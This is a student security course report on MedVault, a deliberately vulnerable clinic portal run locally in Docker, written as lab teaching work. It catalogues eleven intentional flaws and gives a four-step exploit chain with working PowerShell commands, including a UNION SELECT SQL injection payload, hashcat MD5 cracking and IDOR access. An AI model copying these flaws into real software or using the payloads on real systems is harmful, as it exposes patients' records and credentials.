# NATIONAL CYBER SECURITY ACADEMY

Air University

## PROJECT: MEDVAULT
### Healthcare Clinic & Patient Records Portal

**SUBJECT:** WEB APPLICATION SECURITY  
**PHASE 2 / COMPLETE VULNERABLE VERSION + EXPLOITATION**  
**Complete working application with intentional, documented, exploitable vulnerabilities**

**CY-351 | FALL 2026 | WEEK 12**  
**6 December 2026**

---

## PHASE 2 / SECTION 01
### Project & Team Information

MedVault is a clinic portal scoped for the CY-351 semester project. Phase 2 delivers the complete vulnerable version with eleven intentional, documented security flaws spanning six OWASP 2021 categories, a structured findings log with proof-of-concept evidence, and a multi-step exploit chain.

| Field | Value |
|-------|-------|
| Submission phase | Phase 2, Week 12 |
| Implementation branch | `vulnerable` |
| Private repository | github.com/Swaira-Urooj/cy351-medvault-security |

#### 1.1 Assigned Responsibilities

| Role | Name and Roll Number | Main Responsibilities |
|------|---------------------|----------------------|
| Team Lead | Swaira Urooj (231264) | Own the clinical workflow, vulnerability design rationale, and Phase 2 scope. Coordinate integration and review the submission. |
| Member | Waqar UL Hassan (231270) | Own vulnerable authentication, JWT weaknesses, SQL injection, and password storage flaws. |
| Member | Qasim Akbar (231300) | Own the browser exploitation, XSS findings, API demonstrations, and proof-of-concept evidence. |
| Member | Asad Muhammad (231278) | Own the access control vulnerabilities, IDOR testing, and multi-step exploit chain documentation. |

#### 1.2 Phase 2 Deliverables

| Requirement | Where It Is Addressed |
|-------------|----------------------|
| Fully working vulnerable version | All modules functional with intentional flaws. See Sections 2–4. |
| All mandatory modules and API surface functional | OpenAPI includes all 19 operations in the Phase 0 API scope. See Sections 2.2 and 3.1 for the modules and workflow checks. |
| Minimum eight distinct, documented, exploitable vulnerabilities | Eleven vulnerabilities across six OWASP categories. See Section 4. |
| Each finding with location, reproduction, evidence, impact, and rationale | Structured findings log with PoC commands. See `docs/findings-log.md` and Section 4. |
| At least one chained multi-step exploit | CHAIN-01: SQLi → Hash Extraction → Account Takeover → IDOR. See Section 5. |
| API-specific findings present and evidenced | VULN-01 (SQLi), VULN-08 (data exposure), VULN-10 (CORS), VULN-07 (enumeration). See Section 4. |

---

## PHASE 2 / SECTION 02
### Vulnerable Architecture Overview

Phase 2 extends the Phase 1 skeleton with intentional vulnerabilities while keeping the application fully functional. The core appointment workflow still works: patients request appointments, doctors confirm them, and the portal displays the results.

#### 2.1 Changes from Phase 1

| Component | Phase 1 (Secure) | Phase 2 (Vulnerable) |
|-----------|------------------|---------------------|
| Password hashing | Argon2id with salt | MD5 without salt |
| JWT validation | HS256 only, verify issuer/audience | Multiple algorithms including `none`, no issuer/audience check, role from token |
| JWT secret | Error on missing key | Silent fallback to hardcoded secret |
| Login query | Parameterized SQL | f-string interpolation (SQL injection) |
| Login errors | Uniform message | Differentiated (user enumeration) |
| Token lifetime | 15 minutes | 24 hours |
| Appointment access | Ownership check (patient_id/doctor_id) | No ownership check (IDOR) |
| Confirmation | Doctor role + assignment check | No role or assignment check |
| Registration | Not available | Open with user-supplied role |
| `/auth/me` response | id, email, role | Includes password_hash |
| User listing | Not available | All users with hashes exposed |
| CORS | Not configured | Wildcard `*` with credentials |
| Error handling | Generic messages | Verbose with type/message/path |
| Appointment notes | Not available | Stored and rendered via innerHTML (XSS) |
| Token storage | Page memory only | Also in localStorage |
| Pydantic validation | `extra="forbid"` | No extra field restriction |
| Admin endpoints | Not available | No authorization check |

#### 2.2 New API Surface

| Endpoint | Method | Description | Vulnerability |
|----------|--------|-------------|---------------|
| `/api/v1/auth/register` | POST | Self-registration | Mass assignment (role) |
| `/api/v1/auth/users` | GET | List all users | Excessive data exposure |
| `/api/v1/appointments/search` | GET | Search by text | SQL injection (q parameter) |
| `/api/v1/appointments/{id}/cancel` | POST | Cancel appointment | No authorization |
| `/api/v1/admin/appointments` | GET | All appointments | No admin check |

The complete API also exposes the following Phase 2 workflows. The versioned paths in this table are relative to `/api/v1`.

| Module | API operations |
|--------|----------------|
| Session and profile | `POST /auth/logout`, `GET /users/me`, `PATCH /users/me` |
| Medical records | `GET /patients/{id}/records`, `POST /patients/{id}/records`, `GET /records/search` |
| Lab reports | `POST /labs/upload`, `GET /labs/{id}/download` |
| Prescriptions | `POST /prescriptions`, `POST /prescriptions/{id}/dispense` |
| Billing | `POST /invoices/appointments/{id}`, `GET /invoices`, `POST /invoices/{id}/apply-voucher` |
| Admin users | `GET /admin/users`, `PATCH /admin/users/{id}/role` |
| Audit | `GET /audit/logs` |

#### 2.3 Technology Stack

| Component | Technology |
|-----------|-----------|
| Backend | Python 3.13, FastAPI, Uvicorn |
| Database | PostgreSQL 17, Psycopg 3 |
| Frontend | HTML5, CSS, Vanilla JavaScript |
| Auth | MD5 hashing, PyJWT (HS256 with weak validation) |
| Runtime | Docker Compose |

---

## PHASE 2 / SECTION 03
### Functional Verification

The vulnerable version is fully functional. All appointment workflows operate correctly despite the intentional security flaws.

#### 3.1 Working Features

| Feature | Status | Notes |
|---------|--------|-------|
| User login | Working | SQL injection present but normal login works |
| User registration | Working | New endpoint, accepts any role |
| Doctor directory | Working | Role check removed |
| Request appointment | Working | Notes field added |
| List appointments | Working | Scoped per role |
| View single appointment | Working | IDOR present — shows any appointment |
| Confirm appointment | Working | Role check removed |
| Cancel appointment | Working | New endpoint, no auth check |
| Search appointments | Working | SQL injection present |
| Admin appointment list | Working | No authorization check |
| User listing | Working | Exposes all data including hashes |
| Browser portal | Working | XSS via notes, token in localStorage |
| Profile | Verified | Read and update the signed-in user's profile through the API |
| Clinical records | Verified | Create a record as a doctor, then read and search for it |
| Labs | Verified | Upload a demo PDF as lab staff and download it as the patient |
| Prescriptions | Verified | Create as a doctor and dispense as lab staff |
| Billing | Verified | Issue an invoice for a confirmed appointment, list it as the patient, and apply a voucher |
| Role management | Verified | Update a demo account's role as an administrator |
| Audit | Verified | An administrator can review eight event types, including record views, lab downloads, role changes, and billing activity |

An isolated Docker and PostgreSQL smoke test verified that the 100.00 demo invoice received a 10.00 discount with `WELCOME10`. Four concurrent issue requests returned the same invoice. Four concurrent applications of the same code returned the same discount. Re-running database initialization preserved the invoice and voucher.

The same run checked that audit events use actor and resource identifiers. It verified that clinical search terms stayed out of the audit log. The findings log contains the original course evidence excerpts, which were outside the scope of this functionality run.

#### 3.2 Demo Accounts

| Email | Role | Password |
|-------|------|----------|
| patient1@example.test | patient | patient123 |
| patient2@example.test | patient | patient456 |
| doctor1@example.test | doctor | doctor123 |
| doctor2@example.test | doctor | doctor456 |
| lab1@example.test | lab_staff | labdemo123 |
| admin@example.test | admin | admin123 |

#### 3.3 Setup and Run

Generate a local signing key using the [README](../README.md) before starting Compose. The private `.env` stays local. The bundle includes a blank `.env.example`.

```powershell
docker compose up --build -d
docker compose run --rm -T api python -m app.init_db
Invoke-RestMethod http://127.0.0.1:8000/health
```

Open http://127.0.0.1:8000/ in a browser for the portal, or http://127.0.0.1:8000/docs for the Swagger UI.

---

## PHASE 2 / SECTION 04
### Vulnerability Inventory

Eleven distinct vulnerabilities span six OWASP 2021 Top 10 categories. Each finding is documented in `docs/findings-log.md` with location, reproduction steps, evidence, impact analysis, and design rationale.

#### 4.1 Findings Summary

| ID | Vulnerability | OWASP Category | Severity | Code location |
|----|--------------|----------------|----------|-----------|
| VULN-01 | SQL Injection in Login | A03 Injection | Critical | `app/auth.py :: login` |
| VULN-02 | Weak Password Storage (MD5) | A02 Cryptographic Failures | Critical | `app/auth.py :: hash_password, verify_password` |
| VULN-03 | IDOR – No Ownership Check | A01 Broken Access Control | High | `app/appointments.py :: get_appointment` |
| VULN-04 | Broken JWT Validation | A07 Auth Failures | Critical | `app/auth.py :: current_user` |
| VULN-05 | Broken Function-Level Auth | A01 Broken Access Control | High | `app/appointments.py :: confirm_appointment, cancel_appointment, admin_list_all_appointments` |
| VULN-06 | Mass Assignment in Registration | A04 Insecure Design | High | `app/auth.py :: RegisterRequest, register` |
| VULN-07 | User Enumeration | A07 Auth Failures | Medium | `app/auth.py :: login` |
| VULN-08 | Excessive Data Exposure | A01 Broken Access Control | Critical | `app/auth.py :: me, list_users` |
| VULN-09 | Hardcoded JWT Secret | A02 Cryptographic Failures | High | `app/auth.py :: signing_key` |
| VULN-10 | Wildcard CORS + Verbose Errors | A05 Misconfiguration | Medium | `app/main.py :: CORSMiddleware, generic_error_handler` |
| VULN-XSS | Stored XSS via Notes | A03 Injection | High | `app/frontend/assets/portal.js :: appointmentRow, renderDetails` |

#### 4.2 OWASP Category Coverage

| OWASP 2021 Category | Count | Findings |
|---------------------|-------|----------|
| A01 Broken Access Control | 3 | VULN-03, VULN-05, VULN-08 |
| A02 Cryptographic Failures | 2 | VULN-02, VULN-09 |
| A03 Injection | 2 | VULN-01, VULN-XSS |
| A04 Insecure Design | 1 | VULN-06 |
| A05 Security Misconfiguration | 1 | VULN-10 |
| A07 Identification & Auth Failures | 2 | VULN-04, VULN-07 |

#### 4.3 Severity Distribution

| Severity | Count | Findings |
|----------|-------|----------|
| Critical | 4 | VULN-01, VULN-02, VULN-04, VULN-08 |
| High | 5 | VULN-03, VULN-05, VULN-06, VULN-09, VULN-XSS |
| Medium | 2 | VULN-07, VULN-10 |

#### 4.4 API-Specific Findings

| Finding | API Aspect |
|---------|-----------|
| VULN-01 | SQL injection via login request body |
| VULN-07 | Information leakage via differentiated API error responses |
| VULN-08 | Over-permissive API response payloads exposing sensitive fields |
| VULN-10 | CORS misconfiguration allowing cross-origin credential requests |
| Search SQLi | SQL injection via query parameter in appointment search |

---

## PHASE 2 / SECTION 05
### Multi-Step Exploit Chain (CHAIN-01)

This section demonstrates a chained exploit that escalates from zero access to a complete data breach in four steps.

#### 5.1 Chain Overview

```
Unauthenticated attacker
        │
        ▼
Step 1: SQL Injection (VULN-01)
        Extract user table via UNION SELECT
        │
        ▼
Step 2: Crack MD5 Hashes (VULN-02)
        Rainbow table reversal in <1 second
        │
        ▼
Step 3: Authenticate as Doctor
        Login with cracked credentials
        │
        ▼
Step 4: Access All Records (VULN-03 + VULN-05)
        IDOR + admin endpoint = full breach
```

#### 5.2 Step-by-Step Reproduction

**Step 1 — SQL Injection to extract user data:**

```powershell
$body = @{
    email = "' UNION SELECT id, email, password_hash, role FROM users LIMIT 1 OFFSET 0 --"
    password = "x"
} | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body $body
```

Iterate with increasing OFFSET values to extract each user row.

**Step 2 — Crack the MD5 hashes:**

```
482c811da5d5b4bc6d497ffa98491e38 → patient123
<doctor1_hash>                    → doctor123
```

Online lookup or `hashcat -m 0` cracks all in under 1 second.

**Step 3 — Login with stolen credentials:**

```powershell
$login = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"doctor1@example.test","password":"doctor123"}'
$headers = @{ Authorization = "Bearer $($login.access_token)" }
```

**Step 4 — Access all patient records:**

```powershell
# All appointments via admin endpoint
Invoke-RestMethod http://127.0.0.1:8000/api/v1/admin/appointments -Headers $headers

# Individual appointment by UUID (no ownership check)
Invoke-RestMethod http://127.0.0.1:8000/api/v1/appointments/<any-id> -Headers $headers
```

#### 5.3 Chain Impact Assessment

| Step | Access Level | Data Obtained |
|------|-------------|---------------|
| Before attack | None | None |
| After Step 1 | Unauthenticated | All UUIDs, emails, password hashes, roles |
| After Step 2 | Unauthenticated | All plaintext passwords |
| After Step 3 | Doctor-level authenticated | Doctor identity and session token |
| After Step 4 | Full data access | All appointments, patient names, visit details, notes |

The chain demonstrates that vulnerability severity compounds: individually critical flaws combine to create a catastrophic breach scenario.

---

## PHASE 2 / SECTION 06
### Verification and Demo Procedure

#### 6.1 Quick Verification Checklist

| Check | Expected Result |
|-------|----------------|
| `GET /health` | 200 OK |
| Login with demo credentials | Token returned |
| Register with role=doctor | Account created with doctor role |
| SQLi in login | UNION-based data extraction works |
| `/auth/me` response | Includes `password_hash` field |
| `/auth/users` as patient | Returns all users with hashes |
| View other user's appointment | 200 (no ownership check) |
| Patient confirms appointment | 200 (no role check) |
| XSS in notes | Script executes in doctor's browser |
| `/admin/appointments` as patient | Returns all appointments |
| Search with SQLi | Query manipulation works |

#### 6.2 Reproduce Locally

```powershell
# Start the stack
docker compose up --build -d
docker compose run --rm -T api python -m app.init_db

# Verify health
Invoke-RestMethod http://127.0.0.1:8000/health

# Test login
$login = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient1@example.test","password":"patient123"}'

# Test excessive data exposure
$headers = @{ Authorization = "Bearer $($login.access_token)" }
Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/me -Headers $headers
Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/users -Headers $headers

# Test IDOR and admin access
Invoke-RestMethod http://127.0.0.1:8000/api/v1/admin/appointments -Headers $headers

# Stop
docker compose down
```

---

## PHASE 2 / SECTION 07
### Repository & Academic Integrity

This report documents the Phase 2 implementation on the `vulnerable` branch.

| Field | Value |
|-------|-------|
| Branch | `vulnerable` |
| Verification | Chrome, OpenAPI, Docker Compose, PostgreSQL, PowerShell |

#### 7.1 Implementation and Evidence Index

| Artifact | Review Focus |
|----------|-------------|
| `app/auth.py` | SQL injection, MD5 hashing, JWT weaknesses, registration, user enumeration, data exposure |
| `app/appointments.py` | IDOR, broken function-level auth, search SQLi, mass assignment |
| `app/main.py` | CORS misconfiguration, verbose error handling |
| `app/init_db.py` | Schema changes, demo accounts with weak passwords |
| `app/frontend/assets/portal.js` | Stored XSS via innerHTML, localStorage token |
| `app/frontend/index.html` | Notes field for XSS attack surface |
| `docs/findings-log.md` | Complete vulnerability findings with PoC evidence |
| `docs/threat-model.md` | Phase 1 attack surface map (reference) |

#### 7.2 Originality, Ethics, and AI Disclosure

All vulnerabilities are intentional, documented, and scoped to a local Docker environment with fictional demo accounts. The application is not deployed to any public network. AI assisted with implementation, vulnerability design, and report preparation. Team members are responsible for reviewing the code, reproducing the exploits, and explaining the security implications during the viva.

**Supporting material.** CY-351 Semester Project Guidelines, MedVault Phase 1 Report, committed project files, live OpenAPI output, and Docker-backed verification.

---

**END OF PHASE 2**
